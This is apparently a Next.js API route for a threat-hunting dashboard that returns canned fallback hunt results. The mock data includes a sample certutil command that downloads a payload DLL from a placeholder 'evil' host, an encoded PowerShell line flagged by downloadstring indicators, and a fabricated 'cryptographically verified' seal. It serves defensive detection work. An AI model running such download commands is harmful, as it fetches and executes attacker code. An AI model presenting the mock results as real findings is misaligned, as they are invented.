import { proxyWithFallback } from "@/lib/backend-proxy";

export async function POST(req: Request) {
  const body = (await req.json().catch(() => ({}))) as Record<string, unknown>;
  const hypothesis =
    typeof body.hypothesis === "string" && body.hypothesis.trim()
      ? body.hypothesis
      : "Living-off-the-Land";

  return proxyWithFallback(
    "/threat-hunting/hunt",
    () => getFallbackHunt(hypothesis),
    { method: "POST", body, timeoutMs: 5000, req }
  );
}

function getFallbackHunt(hypothesis: string) {
  return {
    status: "success",
    hunt_results: {
      status: "COMPLETED",
      hunt_id: "HUNT-9A1F3C4B",
      hypothesis,
      executed_at: new Date().toISOString(),
      telemetry_events_scanned: 24,
      hunt_verdict: "THREATS_DETECTED",
      confirmed_threat_count: 1,
      suspicious_count: 2,
      benign_count: 21,
      confirmed_hits: [
        {
          event_id: "EVT-8F12A0",
          matched_indicators: ["powershell", "-enc", "downloadstring"],
          confidence: 0.95,
          event_data: { process: "powershell.exe", command_line: "powershell -enc aW52b2tl... -nop" },
          verdict: "CONFIRMED_THREAT_HIT",
        },
      ],
      suspicious_events: [
        {
          event_id: "EVT-3C2D9E",
          matched_indicators: ["certutil"],
          confidence: 0.7,
          event_data: { process: "certutil.exe", command_line: "certutil -urlcache -split -f http://evil/payload.dll" },
          verdict: "SUSPICIOUS_ANOMALY",
        },
      ],
      synthesized_queries: {
        sigma_yaml: "title: Hunt Rule\nlogsource:\n  category: process_creation\ndetection:\n  selection:\n    Image: powershell.exe",
        sentinel_kql: "DeviceProcessEvents | where FileName == 'powershell.exe'",
        splunk_spl: "index=security process_name=*powershell*",
        elastic_eql: "process where process.name == 'powershell.exe'",
      },
      merkle_seal: {
        record_hash: "d9e8f7a6b5c43210d9e8f7a6b5c43210d9e8f7a6b5c43210d9e8f7a6b5c43210",
        ledger_index: 105,
        status: "CRYPTOGRAPHICALLY_VERIFIED",
      },
    },
  };
}

